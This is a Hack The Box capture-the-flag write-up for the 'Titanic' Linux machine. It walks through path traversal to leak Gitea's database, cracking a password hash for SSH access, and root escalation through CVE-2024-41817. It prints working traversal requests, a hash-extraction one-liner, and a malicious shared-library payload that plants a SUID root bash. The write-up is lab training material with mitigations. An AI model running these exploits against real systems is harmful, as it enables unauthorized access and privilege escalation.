# Titanic

| | |
|---|---|
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Retired** | |
| **Date solved** | 2026-12-14 |
| **IP** | 10.129.231.221 |

## Summary

Titanic is an Easy-rated Linux machine built around a ticket-booking web app, with a Gitea instance hosted on a `dev` subdomain. The booking app's ticket download feature is vulnerable to path traversal, which is used to read local files and ultimately exfiltrate the Gitea SQLite database. Cracking a password hash recovered from that database yields SSH access as `developer`. A root-run cron job calling a vulnerable version of ImageMagick (CVE-2024-41817) in a directory writable by `developer` is then abused to load a malicious shared library and escalate to root.

**Attack chain:** Subdomain enumeration → Gitea discovery on `dev.titanic.htb` → path traversal in the `/download?ticket=` parameter → leak of Gitea's `app.ini` and `gitea.db` → extraction and cracking of the `developer` password hash → SSH foothold as `developer` → abuse of CVE-2024-41817 (ImageMagick untrusted search path) via a root cron job → SUID root shell.

## Tools used

- nmap
- gobuster
- Burp Suite (Repeater)
- curl
- sqlite3
- hashcat
- gcc

## Enumeration

### Port scan

```
nmap -sC -sV -p- -T4 -oN nmapscans/titanic_machine 10.129.231.221
```

Notable results:

| Port | Service | Version | Notes |
|------|---------|---------|-------|
| 22 | SSH | | |
| 80 | HTTP | Apache | |

### Service enumeration

Virtual host enumeration against the main site turned up a working subdomain:

```
gobuster vhost -u http://titanic.htb -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain -t 50 -q --no-progress -o titanic_gobuster.txt
```

Most hits returned 301 redirects with near-identical ~300 byte responses, except `dev.titanic.htb`, which returned a 200 with a 13982 byte body. Adding it to `/etc/hosts` revealed a Gitea instance.

Directory brute-forcing against `dev.titanic.htb`:

```
gobuster dir -u http://dev.titanic.htb -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -x php,json
```

Key paths found: `/developer` (200), `/administrator` (200, nothing interesting), and Gitea's standard paths (`/explore`, `/user/login`, etc., redirecting since unauthenticated).

`/developer` exposed two Docker Compose files:

- `docker-config/gitea` — showed Gitea's data volume mounted at `/home/developer/gitea/data`, plus an optional SSH port mapping.
- `docker-config/mysql` — exposed MySQL credentials in plaintext, including `MYSQL_ROOT_PASSWORD`, a `tickets` database, and a `sql_svc` user/password.

`/developer` also indicated the main site's backend runs on Flask.

## Foothold

### Vulnerability

While testing the "Book Now" flow in Burp Suite, booking with fake details triggered a request to `/book`, which returned a response from `/download?ticket=<uuid>.json`. The `ticket` parameter looked like a direct file reference, suggesting path traversal.

### Exploitation

Sending the download request to Repeater and swapping the ticket value confirmed traversal:

```
GET /download?ticket=/etc/passwd HTTP/1.1
Host: titanic.htb
```

This returned the contents of `/etc/passwd`. Using the data volume path leaked earlier (`/home/developer/gitea/data`), the same technique was used to pull Gitea's config:

```
GET /download?ticket=/home/developer/gitea/data/gitea/conf/app.ini HTTP/1.1
Host: titanic.htb
```

This confirmed the location of Gitea's SQLite database at `/data/gitea/gitea.db`, which was exfiltrated with:

```
curl http://titanic.htb/download?ticket=/home/developer/gitea/data/gitea/gitea.db -o gitea.db
```

Querying the `user` table exposed password hashes and salts for the `administrator` and `developer` Gitea accounts.

The hashes needed reformatting for hashcat. *(Command sourced from the internet — see References.)*

```bash
sqlite3 gitea.db "select passwd,salt,name from user" | while read data; do digest=$(echo "$data" | cut -d'|' -f1 | xxd -r -p | base64); salt=$(echo "$data" | cut -d'|' -f2 | xxd -r -p | base64); name=$(echo $data | cut -d'|' -f 3); echo "${name}:sha256:50000:${salt}:${digest}"; done | tee gitea.hashes
```

Cracking with hashcat against rockyou.txt:

```bash
hashcat gitea.hashes /usr/share/wordlists/rockyou.txt --user
```

Only `developer`'s hash cracked, yielding the password `25282528`.

## Privilege escalation: user

SSH access was obtained directly using the cracked credentials:

```
ssh developer@titanic.htb
# password: 25282528
```

This gave access to the user flag.

## Privilege escalation: root

Enumeration on the box revealed `/opt/scripts/identify_images.sh`, which uses ImageMagick to extract image metadata as part of a root cron job.

```bash
cat /opt/scripts/identify_images.sh
magick --version
ls -la /opt/app/static/assets/images/
```

`magick --version` showed version 7.1.1-35. *(A Google search for "imagemagick privilege escalation vulnerability" identified this as vulnerable — see References.)* This version is affected by **CVE-2024-41817**, an untrusted search path flaw that lets ImageMagick load an attacker-controlled shared library from its current working directory.

The cron job runs `magick identify` once per minute against image files in a directory writable by `developer` — `/opt/app/static/assets/images/`.

```bash
ldd $(which magick)
```

This identified the shared library name ImageMagick resolves, which was then spoofed.

*(Worked through with AI assistance (Claude) for guidance on the CVE mechanics and exploit steps — unable to get this working independently to retrieve the root flag.)*

```bash
cat > /tmp/payload.c << 'EOF'
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void init() {
    setuid(0);
    setgid(0);
    system("cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash");
}
EOF
```

The `constructor` attribute makes this code run the instant the shared library is loaded — with the privileges of whatever process loads it (root, via the cron job).

```bash
gcc -shared -fPIC -o /tmp/libxcb.so.1 /tmp/payload.c
mv /tmp/libxcb.so.1 /opt/app/static/assets/images/
echo "fake" > /opt/app/static/assets/images/trigger.jpg
```

Compiled the payload as a shared object named to match the library ImageMagick resolves, dropped it into the cron job's working directory, and added a dummy `.jpg` so the cron's `find ... -name "*.jpg" | xargs magick identify` would trigger the load.

```bash
sleep 65
ls -la /tmp/rootbash
```

After the cron fired, a SUID-root copy of bash appeared at `/tmp/rootbash`.

```bash
/tmp/rootbash -p
id
cat /root/root.txt
```

Confirmed `euid=0(root)` and read the root flag.

## Lessons learned

- Path traversal in file-download endpoints can be used to read arbitrary files readable by the web server, including application config and database files — always validate and canonicalize user-supplied file paths.
- Docker Compose files and other config left reachable over HTTP can leak volume mounts, credentials, and internal paths that materially speed up exploitation.
- Password hashes exported from one application's database format often need manual reformatting to match hashcat's expected input — understanding the underlying hashing scheme (algorithm, iterations, salt/digest encoding) is necessary to do this correctly.
- Running privileged cron jobs against files in a directory writable by a lower-privileged user is dangerous, especially when the invoked binary has known search-path vulnerabilities (CVE-2024-41817).
- Keeping software (ImageMagick here) up to date closes off known CVEs that are otherwise trivial to weaponize once a writable working directory is available.

## Mitigations

- Sanitize and canonicalize the `ticket` parameter server-side; reject paths containing `../` or absolute paths, and serve files only from an allow-listed directory.
- Do not expose Docker Compose files, internal documentation, or similar config under a public web root.
- Avoid embedding plaintext credentials in Compose/config files; use secrets management instead.
- Upgrade ImageMagick past the version affected by CVE-2024-41817, or avoid running it against files in directories writable by untrusted/lower-privileged users.
- Ensure cron jobs run with the minimum privilege necessary rather than as root, and avoid operating on attacker-writable directories.

## References

- [NVD - CVE-2024-41817](https://nvd.nist.gov/vuln/detail/CVE-2024-41817)
- Google search: "imagemagick privilege escalation vulnerability" — used to identify the relevant CVE
- Hash-reformatting one-liner for Gitea's sqlite password format, sourced from the internet (exact source not retained)
- AI assistance (Claude) — used for guidance on the mechanics and exploitation steps of CVE-2024-41817 during root privilege escalation

*Flags intentionally omitted.*
